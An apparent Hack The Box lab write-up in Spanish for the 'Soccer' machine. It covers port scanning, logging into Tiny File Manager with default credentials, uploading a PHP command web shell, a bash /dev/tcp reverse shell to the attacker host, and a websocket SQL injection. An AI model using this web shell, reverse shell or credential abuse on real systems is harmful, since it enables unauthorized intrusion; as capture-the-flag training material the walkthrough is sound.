---
hidden: true
icon: linux
---

# Soccer

{% embed url="https://app.hackthebox.com/machines/Soccer" %}

{% hint style="warning" %}
**Skills:**

*
{% endhint %}

creation espace de travail

```bash
mkdir {nmap,content,script,exploit}

ping -c 1 10.129.15.77
```

<figure><img src="../../.gitbook/assets/image (3140).png" alt=""><figcaption></figcaption></figure>

scan nmap

```bash
nmap -p- --open -sS -Pn --min-rate 5000 -vvvv 10.129.15.77 -oG allPorts
```

ports

> 22,80,9091

<figure><img src="../../.gitbook/assets/image (3141).png" alt=""><figcaption></figcaption></figure>

scan version ports

```bash
nmap -sCV -p22,80,9091 10.129.15.77 -oN targeted  
```

<figure><img src="../../.gitbook/assets/image (3142).png" alt=""><figcaption></figcaption></figure>

etc hosts

```bash
echo '10.129.15.77 soccer.htb' >> /etc/hosts
```

si hacmeos un poquito de fuzzing vemos que hay una carpeta llaamda tiny

```bash
gobuster dir -w `fzf-wordlists` -u http://soccer.htb -t 100 
```

<figure><img src="../../.gitbook/assets/image (3143).png" alt=""><figcaption></figcaption></figure>

si vamos hay tiny file manager por detras

{% embed url="https://tinyfilemanager.github.io/" %}

<figure><img src="../../.gitbook/assets/image (3144).png" alt=""><figcaption></figcaption></figure>

si buscamos en internet las creds por defecto de este cms vemos que son&#x20;

* admin:admin@123
* user:12345

<figure><img src="../../.gitbook/assets/image (3145).png" alt=""><figcaption></figcaption></figure>

y ambos funcionan nos podemos conectar&#x20;

y nos conectmoas como amdin y tenemos esto&#x20;

<figure><img src="../../.gitbook/assets/image (3146).png" alt=""><figcaption></figcaption></figure>

vamos para recuperar con uplaod file  el cmd.php con el contenido siguiente

```bash
<?php if(isset($_REQUEST['cmd'])){ echo '<pre>'; $cmd = ($_REQUEST['cmd']); system($cmd); echo '</pre>'; die; }?>
```

```bash
http://10.10.15.2:8080/cmd.php
```

<figure><img src="../../.gitbook/assets/image (3148).png" alt=""><figcaption></figcaption></figure>

y tenemos acceso&#x20;

<figure><img src="../../.gitbook/assets/image (3149).png" alt=""><figcaption></figcaption></figure>

ebn esta url

```bash
http://soccer.htb/tiny/uploads/cmd.php?cmd=id
```

<figure><img src="../../.gitbook/assets/image (3156).png" alt=""><figcaption></figcaption></figure>

estasbrelcemos una reverse shell

```bash
nc -nvlp 4444
```

y hacemos la revershell

```bash
bash -c "bash -i >%26 /dev/tcp/10.10.15.2/4444 0>%261"
```

teenmso la shell

<figure><img src="../../.gitbook/assets/image (3157).png" alt=""><figcaption></figcaption></figure>

hacemos el traitement de la tty

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Then press Ctrl+Z.
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

vemos que hay el puerto 3000

<figure><img src="../../.gitbook/assets/image (3158).png" alt=""><figcaption></figcaption></figure>

en el etc  hosts vemos que tambien hay este dns soc-player.soccer.htb

<figure><img src="../../.gitbook/assets/image (3169).png" alt=""><figcaption></figcaption></figure>

nso creamos una cuenta y tenemos esto este es mi ticekt 71831

<figure><img src="../../.gitbook/assets/image (3160).png" alt=""><figcaption></figcaption></figure>

y vemos que en el codigo fuente intenta conexctsr a soc plat soccer .htb en el puerto 9091

<figure><img src="../../.gitbook/assets/image (3163).png" alt=""><figcaption></figcaption></figure>

entoncws se pued ebuscar por web socket

<figure><img src="../../.gitbook/assets/image (3170).png" alt=""><figcaption></figcaption></figure>

vemos que hay una sqli&#x20;

```bash
0 union select 1,2,3-- -
```

* Ticket Exists

<figure><img src="../../.gitbook/assets/image (3192).png" alt=""><figcaption></figcaption></figure>
